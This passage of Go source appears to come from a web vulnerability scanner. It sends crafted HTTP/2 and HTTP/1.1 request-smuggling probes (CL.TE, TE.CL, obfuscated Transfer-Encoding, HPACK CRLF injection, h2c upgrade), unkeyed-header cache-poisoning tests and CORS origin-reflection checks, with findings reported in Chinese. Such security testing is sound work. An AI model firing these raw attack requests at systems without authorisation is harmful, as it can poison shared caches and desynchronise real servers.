		framer := http2.NewFramer(conn, conn)
		framer.ReadMetaHeaders = hpack.NewDecoder(4096, nil)
		if err := framer.WriteSettings(); err != nil {
			return false
		}
		if err := sendFn(framer); err != nil {
			return false
		}
		gotHeaders := false
		gotReject := false
		respHdrs := http.Header{}
		readDeadline := time.Now().Add(2500 * time.Millisecond)
		for time.Now().Before(readDeadline) {
			f, ferr := framer.ReadFrame()
			if ferr != nil {
				if ne, ok := ferr.(net.Error); ok && ne.Timeout() && !gotHeaders && !gotReject {
					return true
				}
				break
			}
			switch fh := f.(type) {
			case *http2.SettingsFrame:
				if !fh.IsAck() {
					_ = framer.WriteSettingsAck()
				}
			case *http2.MetaHeadersFrame:
				gotHeaders = true
				for _, hf := range fh.Fields {
					respHdrs.Add(hf.Name, hf.Value)
				}
				if checkHeaders != nil && checkHeaders(respHdrs) {
					return true
				}
			case *http2.HeadersFrame:
				gotHeaders = true
			case *http2.RSTStreamFrame, *http2.GoAwayFrame:
				gotReject = true
			}
			if gotReject {
				break
			}
		}
		return false
	}
	cases := []h2Case{
		{
			name:     "h2_te_desync_timing",
			injected: "H2 :transfer-encoding=chunked + cl=0 (2/2 replay)",
			note:     "HTTP/2 H2.TE request smuggling confirmed (2/2 replay)",
			probeFn: func() bool {
				return runH2Session(func(framer *http2.Framer) error {
					var hdrBuf bytes.Buffer
					enc := hpack.NewEncoder(&hdrBuf)
					_ = enc.WriteField(hpack.HeaderField{Name: ":method", Value: "POST"})
					_ = enc.WriteField(hpack.HeaderField{Name: ":scheme", Value: "https"})
					_ = enc.WriteField(hpack.HeaderField{Name: ":authority", Value: u.Host})
					_ = enc.WriteField(hpack.HeaderField{Name: ":path", Value: reqPath})
					_ = enc.WriteField(hpack.HeaderField{Name: "transfer-encoding", Value: "chunked"})
					_ = enc.WriteField(hpack.HeaderField{Name: "content-length", Value: "0"})
					if err := framer.WriteHeaders(http2.HeadersFrameParam{
						StreamID: 1, BlockFragment: hdrBuf.Bytes(), EndHeaders: true, EndStream: false,
					}); err != nil {
						return err
					}
					return framer.WriteData(1, false, []byte("5\r\nHELLO\r\n"))
				}, nil)
			},
		},
		{
			name:     "h2_cl_desync_timing",
			injected: "H2 :content-length=10 with 3-byte EndStream=true DATA (2/2 replay)",
			note:     "HTTP/2 H2.CL request smuggling confirmed (2/2 replay)",
			probeFn: func() bool {
				return runH2Session(func(framer *http2.Framer) error {
					var hdrBuf bytes.Buffer
					enc := hpack.NewEncoder(&hdrBuf)
					_ = enc.WriteField(hpack.HeaderField{Name: ":method", Value: "POST"})
					_ = enc.WriteField(hpack.HeaderField{Name: ":scheme", Value: "https"})
					_ = enc.WriteField(hpack.HeaderField{Name: ":authority", Value: u.Host})
					_ = enc.WriteField(hpack.HeaderField{Name: ":path", Value: reqPath})
					_ = enc.WriteField(hpack.HeaderField{Name: "content-length", Value: "10"})
					if err := framer.WriteHeaders(http2.HeadersFrameParam{
						StreamID: 1, BlockFragment: hdrBuf.Bytes(), EndHeaders: true, EndStream: false,
					}); err != nil {
						return err
					}
					return framer.WriteData(1, true, []byte("abc"))
				}, nil)
			},
		},
		{
			name:     "h2_header_crlf_desync",
			injected: "H2 HPACK header value CRLF injection (2/2 replay)",
			note:     "HTTP/2 HPACK header CRLF desync confirmed (2/2 replay)",
			probeFn: func() bool {
				return runH2Session(func(framer *http2.Framer) error {
					var hdrBuf bytes.Buffer
					enc := hpack.NewEncoder(&hdrBuf)
					_ = enc.WriteField(hpack.HeaderField{Name: ":method", Value: "POST"})
					_ = enc.WriteField(hpack.HeaderField{Name: ":scheme", Value: "https"})
					_ = enc.WriteField(hpack.HeaderField{Name: ":authority", Value: u.Host})
					_ = enc.WriteField(hpack.HeaderField{Name: ":path", Value: reqPath})
					_ = enc.WriteField(hpack.HeaderField{Name: "x-artex-crlf", Value: "1\r\nX-Artex-CRLF: " + token + "\r\nTransfer-Encoding: chunked"})
					if err := framer.WriteHeaders(http2.HeadersFrameParam{
						StreamID: 1, BlockFragment: hdrBuf.Bytes(), EndHeaders: true, EndStream: false,
					}); err != nil {
						return err
					}
					return framer.WriteData(1, false, []byte("5\r\nHELLO\r\n"))
				}, func(hdrs http.Header) bool {
					return strings.TrimSpace(hdrs.Get("X-Artex-CRLF")) == token
				})
			},
		},
	}
	for _, hc := range cases {
		if ctx != nil && ctx.Err() != nil {
			break
		}
		confirmed := hc.probeFn() && hc.probeFn()
		*probes = append(*probes, ProbeResult{
			Name:     hc.name,
			Injected: hc.injected,
			Hit:      confirmed,
			Detail:   verdictText(confirmed, "2/2 次复测均确认 "+hc.note, "HTTP/2 拒绝或未稳定复现 "+hc.name),
		})
		if confirmed {
			return true, hc.note
		}
	}
	return false, ""
}

func isProbeTimeoutErr(err error) bool {
	if err == nil {
		return false
	}
	if errors.Is(err, context.DeadlineExceeded) {
		return true
	}
	var ne net.Error
	if errors.As(err, &ne) && ne.Timeout() {
		return true
	}
	low := strings.ToLower(err.Error())
	return strings.Contains(low, "timeout") || strings.Contains(low, "deadline")
}

func sendRawHTTP11Probe(ctx context.Context, client *http.Client, u *url.URL, rawWire string, timeout time.Duration) (int, time.Duration, error) {
	if ctx == nil {
		ctx = context.Background()
	}
	if timeout <= 0 {
		timeout = 3500 * time.Millisecond
	}
	dialCtx, cancelDial := context.WithTimeout(ctx, timeout)
	conn, err := dialHTTP11DesyncConn(dialCtx, client, u)
	cancelDial()
	if err != nil {
		return 0, 0, err
	}
	defer conn.Close()
	// Bind close watcher only to parent ctx so per-probe timeout fires cleanly via
	// conn.SetDeadline (yielding a timeout error rather than net.ErrClosed race).
	stopWatch := context.AfterFunc(ctx, func() {
		_ = conn.Close()
	})
	defer stopWatch()

	deadline := time.Now().Add(timeout)
	if d, ok := ctx.Deadline(); ok && d.Before(deadline) {
		deadline = d
	}
	_ = conn.SetDeadline(deadline)
	t0 := time.Now()
	if _, err := io.WriteString(conn, rawWire); err != nil {
		if ctx.Err() != nil {
			return 0, time.Since(t0), ctx.Err()
		}
		return 0, time.Since(t0), err
	}
	reqMethod := http.MethodPost
	if sp := strings.IndexByte(rawWire, ' '); sp > 0 && sp <= 16 {
		cand := strings.ToUpper(strings.TrimSpace(rawWire[:sp]))
		if cand != "" {
			reqMethod = cand
		}
	}
	br := bufio.NewReader(conn)
	resp, rerr := http.ReadResponse(br, &http.Request{Method: reqMethod})
	el := time.Since(t0)
	if rerr != nil {
		if ctx.Err() != nil {
			return 0, el, ctx.Err()
		}
		return 0, el, rerr
	}
	// Do not block inside resp.Body.Close() draining an unbounded chunked or keep-alive
	// response from a desync probe; defer conn.Close() terminates the single-use socket cleanly.
	if resp.Body != nil && resp.ContentLength == 0 && len(resp.TransferEncoding) == 0 && resp.StatusCode != http.StatusSwitchingProtocols {
		_ = resp.Body.Close()
	}
	return resp.StatusCode, el, nil
}

func probeHTTP11RequestSmuggling(ctx context.Context, client *http.Client, targetURL string, probes *[]ProbeResult) (bool, string) {
	u, err := url.Parse(targetURL)
	if err != nil || u.Hostname() == "" || (u.Scheme != "http" && u.Scheme != "https") {
		return false, ""
	}
	reqPath := u.RequestURI()
	if reqPath == "" {
		reqPath = "/"
	}
	hostHdr := u.Host
	// Clean baseline timing request
	cleanReq := fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nConnection: close\r\nContent-Length: 2\r\n\r\n{}", reqPath, hostHdr)
	baseStatus, baseDur, baseErr := sendRawHTTP11Probe(ctx, client, u, cleanReq, 3*time.Second)
	if baseErr != nil || baseStatus == 0 {
		return false, ""
	}
	smuggleCases := []struct {
		name string
		wire string
		ctrl string
	}{
		{
			"http_desync_cl_te_timing",
			// Compare CL+TE differential against pure TE incomplete-chunk control:
			// compliant single-hop TE servers wait on BOTH (no CL/TE split), whereas a CL.TE proxy+backend
			// splits only when CL disagrees.
			fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nZ\r\nQ", reqPath, hostHdr),
			fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nZ\r\nQ", reqPath, hostHdr),
		},
		{
			"http_desync_te_cl_timing",
			// TE sends terminating chunk "0\r\n\r\n", CL declares 6 bytes (one extra byte);
			// single-hop TE servers complete immediately while TE-frontend + CL-backend hangs waiting.
			fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n", reqPath, hostHdr),
			"",
		},
		{
			"http_desync_obfuscated_te_timing",
			fmt.Sprintf("POST %s HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\nContent-Length: 6\r\nTransfer-Encoding: xchunked\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n", reqPath, hostHdr),
			"",
		},
	}
	for _, sc := range smuggleCases {
		if ctx.Err() != nil {
			return false, ""
		}
		st, el, serr := sendRawHTTP11Probe(ctx, client, u, sc.wire, 3500*time.Millisecond)
		if ctx.Err() != nil {
			return false, ""
		}
		timedOut := isProbeTimeoutErr(serr)
		anomalyDelay := baseDur < 600*time.Millisecond && el >= 2500*time.Millisecond && (timedOut || st == http.StatusRequestTimeout || st == http.StatusGatewayTimeout)
		if anomalyDelay && sc.ctrl != "" {
			// Reject single-hop RFC TE servers where an identical TE-only control ALSO waits for chunk terminator.
			cst, cel, cserr := sendRawHTTP11Probe(ctx, client, u, sc.ctrl, 3500*time.Millisecond)
			if ctx.Err() != nil {
				return false, ""
			}
			ctimedOut := isProbeTimeoutErr(cserr)
			if cel >= 2500*time.Millisecond && (ctimedOut || cst == http.StatusRequestTimeout || cst == http.StatusGatewayTimeout) {
				anomalyDelay = false
			}
		}
		if anomalyDelay {
			// Verify repeatability once before marking positive
			st2, el2, serr2 := sendRawHTTP11Probe(ctx, client, u, sc.wire, 3500*time.Millisecond)
			if ctx.Err() != nil {
				return false, ""
			}
			t2 := isProbeTimeoutErr(serr2)
			hit := baseDur < 600*time.Millisecond && el2 >= 2500*time.Millisecond && (t2 || st2 == http.StatusRequestTimeout || st2 == http.StatusGatewayTimeout)
			*probes = append(*probes, ProbeResult{
				Name: sc.name, Injected: sc.name, Hit: hit,
				Detail: verdictText(hit, fmt.Sprintf("HTTP/1.1 CL/TE 差分走私探测连续两次触发延迟锁定 (baseline=%dms, probe1=%dms/%d, probe2=%dms/%d)", baseDur.Milliseconds(), el.Milliseconds(), st, el2.Milliseconds(), st2), "未复现走私延迟差异"),
			})
			if hit {
				return true, "HTTP/1.1 CL.TE/TE.CL desync differential confirmed"
			}
			continue
		}
		*probes = append(*probes, ProbeResult{
			Name: sc.name, Injected: sc.name, Hit: false,
			Detail: fmt.Sprintf("HTTP/1.1 desync baseline=%dms probe=%dms status=%d", baseDur.Milliseconds(), el.Milliseconds(), st),
		})
	}
	h2cWire := fmt.Sprintf("GET %s HTTP/1.1\r\nHost: %s\r\nConnection: Upgrade, HTTP2-Settings\r\nUpgrade: h2c\r\nHTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA\r\n\r\n", reqPath, hostHdr)
	h2cCheck := func() bool {
		st, _, serr := sendRawHTTP11Probe(ctx, client, u, h2cWire, 3*time.Second)
		return serr == nil && st == http.StatusSwitchingProtocols
	}
	if h2cCheck() && h2cCheck() {
		*probes = append(*probes, ProbeResult{
			Name:     "http_desync_h2c_upgrade",
			Injected: "Upgrade: h2c",
			Hit:      true,
			Detail:   "2/2 次复测均返回 101 Switching Protocols (Upgrade: h2c)，代理允许 h2c 隧道走私",
		})
		return true, "HTTP/1.1 Upgrade: h2c smuggling confirmed (2/2 replay)"
	}
	*probes = append(*probes, ProbeResult{
		Name: "http_desync_h2c_upgrade", Injected: "Upgrade: h2c", Hit: false,
		Detail: "服务端未接受 Upgrade: h2c 隧道切换",
	})
	return false, ""
}

// RunCachePoisoning probes unkeyed header cache poisoning (X-Forwarded-Host, X-Forwarded-Scheme,
// X-Original-URL, etc.) using a unique cache-buster and a clean follow-up request to verify cache-hit persistence.
func RunCachePoisoning(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	var probes []ProbeResult
	noRedir := *client
	noRedir.CheckRedirect = func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }

	uBase, err := url.Parse(targetURL)
	if err != nil || (uBase.Scheme != "http" && uBase.Scheme != "https") {
		return &Result{Class: "cache_poisoning", Verdict: VerdictFail, Token: token, Note: "无效的目标 URL"}
	}
	poisonHost := "poison-" + token + ".example.invalid"
	poisonPath := "/artex-cp-" + token
	type cpCase struct {
		name string
		hdr  string
		val  string
		kind string // host | scheme | url
	}
	cases := []cpCase{
		{"cache_poison_xfh", "X-Forwarded-Host", poisonHost, "host"},
		{"cache_poison_xhost", "X-Host", poisonHost, "host"},
		{"cache_poison_xf_server", "X-Forwarded-Server", poisonHost, "host"},
		{"cache_poison_xf_scheme", "X-Forwarded-Scheme", "http", "scheme"},
		{"cache_poison_xf_proto", "X-Forwarded-Proto", "http", "scheme"},
		{"cache_poison_x_orig_url", "X-Original-URL", poisonPath, "url"},
		{"cache_poison_x_rewrite_url", "X-Rewrite-URL", poisonPath, "url"},
	}
	for _, rawSeed := range append(append([]string(nil), spec.CustomPayloads...), spec.HintPayloads...) {
		if k, v, ok := strings.Cut(rawSeed, ":"); ok {
			hk := strings.TrimSpace(k)
			hv := strings.TrimSpace(v)
			if hk != "" && hv != "" {
				cases = append([]cpCase{{name: "cache_poison_custom", hdr: hk, val: hv, kind: "host"}}, cases...)
			}
		}
	}

	cleanSpec := deriveSpec(spec, func(s *TargetSpec) {
		s.Method = http.MethodGet
		s.ParamIn = "header"
	})
	baseCBURL := *uBase
	bq := baseCBURL.Query()
	bq.Set("artex_cb", token+"_base")
	baseCBURL.RawQuery = bq.Encode()
	baseSt, baseBody, baseHdr, _, baseErr := doSpecProbe(ctx, &noRedir, baseCBURL.String(), "", "", cleanSpec)
	if baseErr != nil {
		return finalizeResultTelemetry(joinProbes("cache_poisoning", token, probes, "基线请求失败: "+baseErr.Error()), spec, false, false, 0)
	}

	wafBlocked := false
	rateLimited := false
	var retryAfterMs int64
	trackProbeTelemetry(baseSt, baseHdr, &wafBlocked, &rateLimited, &retryAfterMs)

	for i, tc := range cases {
		if ctx != nil && ctx.Err() != nil {
			break
		}
		// Fresh untouched cache-buster per probe so the baseline request does not pre-warm the cache key.
		cbURL := *uBase
		q := cbURL.Query()
		q.Set("artex_cb", fmt.Sprintf("%s_%d", token, i))
		cbURL.RawQuery = q.Encode()
		cbStr := cbURL.String()

		pSpec := deriveSpec(cleanSpec, func(s *TargetSpec) {
			if s.Headers == nil {
				s.Headers = map[string]string{}
			}
			setHeaderCI(s.Headers, tc.hdr, tc.val)
		})
		pSt, pBody, pHdr, _, pErr := doSpecProbe(ctx, &noRedir, cbStr, "", "", pSpec)
		if pErr != nil {
			continue
		}
		trackProbeTelemetry(pSt, pHdr, &wafBlocked, &rateLimited, &retryAfterMs)

		checkEffect := func(st int, body string, hdr http.Header) bool {
			loc := ""
			if hdr != nil {
				loc = hdr.Get("Location")
			}
			baseLoc := ""
			if baseHdr != nil {
				baseLoc = baseHdr.Get("Location")
			}
			switch tc.kind {
			case "host":
				return (strings.Contains(body, tc.val) && !strings.Contains(baseBody, tc.val)) ||
					(strings.Contains(loc, tc.val) && !strings.Contains(baseLoc, tc.val))
			case "scheme":
				if st >= 300 && st < 400 && baseSt < 300 && strings.HasPrefix(strings.ToLower(loc), "http://") {
					return true
				}
				return strings.Contains(body, "http://"+uBase.Host) && !strings.Contains(baseBody, "http://"+uBase.Host)
			case "url":
				if st != baseSt {
					return true
				}
				return len(body) != len(baseBody) && (strings.Contains(body, poisonPath) || len(strings.TrimSpace(body)) > 0 && body != baseBody && len(body)+32 <= len(baseBody) || len(body) >= len(baseBody)+32)
			}
			return false
		}

		poisoned := checkEffect(pSt, pBody, pHdr)
		persisted := false
		cacheNote := ""
		if poisoned {
			// Mandatory clean follow-up request on the exact same cache-buster URL without the poison header
			fSt, fBody, fHdr, _, fErr := doSpecProbe(ctx, &noRedir, cbStr, "", "", cleanSpec)
			if fErr == nil {
				trackProbeTelemetry(fSt, fHdr, &wafBlocked, &rateLimited, &retryAfterMs)
				persisted = checkEffect(fSt, fBody, fHdr)
				if fHdr != nil {
					for _, ch := range []string{"X-Cache", "CF-Cache-Status", "X-Proxy-Cache", "Age"} {
						if cv := strings.TrimSpace(fHdr.Get(ch)); cv != "" {
							cacheNote += ch + "=" + cv + " "
						}
					}
				}
			}
		}
		probes = append(probes, ProbeResult{
			Name:     tc.name,
			Injected: tc.hdr + ": " + tc.val,
			Hit:      persisted,
			Detail: verdictText(persisted,
				fmt.Sprintf("缓存投毒命中：%s 污染效果在无头干净复测请求中持久化 (%s)", tc.hdr, strings.TrimSpace(cacheNote)),
				verdictText(poisoned, "头部仅单次反射未写入共享缓存（干净复测已恢复）", "未触发非键控头部影响"),
			),
		})
		if persisted {
			return finalizeResultTelemetry(joinProbes("cache_poisoning", token, probes, "cache poisoning verified via clean cache-hit persistence check"), spec, wafBlocked, rateLimited, retryAfterMs)
		}
	}
	return finalizeResultTelemetry(joinProbes("cache_poisoning", token, probes, ""), spec, wafBlocked, rateLimited, retryAfterMs)
}

// RunCORS verifies arbitrary Origin reflection and null-origin trust combined with Access-Control-Allow-Credentials: true.
func RunCORS(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	var probes []ProbeResult
	evilOrigin := "https://evil-" + token + ".example.invalid"
	uParsed, _ := url.Parse(targetURL)
	subOrigin := "https://sub.example.invalid"
	if uParsed != nil && uParsed.Hostname() != "" {
		subOrigin = "https://artex." + uParsed.Hostname()
	}

	origins := []struct {
		name   string
		origin string
	}{
		{"arbitrary_origin_reflect", evilOrigin},
		{"null_origin_trust", "null"},
		{"subdomain_prefix_trust", subOrigin},
	}
	wafBlocked := false
	rateLimited := false
	var retryAfterMs int64
	for _, tc := range origins {
		if ctx != nil && ctx.Err() != nil {
			break
		}
		s := deriveSpec(spec, func(stSpec *TargetSpec) {
			if stSpec.Headers == nil {
				stSpec.Headers = map[string]string{}
			}
			setHeaderCI(stSpec.Headers, "Origin", tc.origin)
		})
		st, _, hdr, _, err := doSpecProbe(ctx, client, targetURL, "", "", s)
		trackProbeTelemetry(st, hdr, &wafBlocked, &rateLimited, &retryAfterMs)
		if err != nil || hdr == nil {
			continue
		}
		acao := strings.TrimSpace(hdr.Get("Access-Control-Allow-Origin"))
		acac := strings.EqualFold(strings.TrimSpace(hdr.Get("Access-Control-Allow-Credentials")), "true")
		hit := strings.EqualFold(acao, tc.origin) && acac
		probes = append(probes, ProbeResult{
			Name:     tc.name,
			Injected: "Origin: " + tc.origin,
			Hit:      hit,
			Detail:   verdictText(hit, fmt.Sprintf("Access-Control-Allow-Origin=%q 且 Allow-Credentials=true，存在跨域凭据窃取", acao), fmt.Sprintf("CORS 安全（ACAO=%q ACAC=%v）", acao, acac)),
		})
		if hit {
			return finalizeResultTelemetry(joinProbes("cors", token, probes, "CORS credentialed origin reflection confirmed"), spec, wafBlocked, rateLimited, retryAfterMs)
		}
	}
	if uParsed != nil && uParsed.Hostname() != "" {
		suffixOrigin := "https://" + uParsed.Hostname() + ".evil-" + token + ".example.invalid"
		s := withBypassHeaders(spec, map[string]string{"Origin": suffixOrigin})
		st, _, hdr, _, err := doSpecProbe(ctx, client, targetURL, "", "", s)
		if err == nil && hdr != nil {
			trackProbeTelemetry(st, hdr, &wafBlocked, &rateLimited, &retryAfterMs)
			acao := strings.TrimSpace(hdr.Get("Access-Control-Allow-Origin"))
			acac := strings.EqualFold(strings.TrimSpace(hdr.Get("Access-Control-Allow-Credentials")), "true")
			hit := strings.EqualFold(acao, suffixOrigin) && acac
			probes = append(probes, ProbeResult{
				Name: "cors_suffix_waf_bypass", Injected: "Origin: " + suffixOrigin, Hit: hit,
				Detail: verdictText(hit, "域名后缀信任 Bypass 触发凭据级 CORS", "CORS 后缀变体安全"),
			})
			if hit {
				return finalizeResultTelemetry(joinProbes("cors", token, probes, "CORS suffix origin reflection confirmed"), spec, wafBlocked, rateLimited, retryAfterMs)
			}
		}
	}
	return finalizeResultTelemetry(joinProbes("cors", token, probes, ""), spec, wafBlocked, rateLimited, retryAfterMs)
}
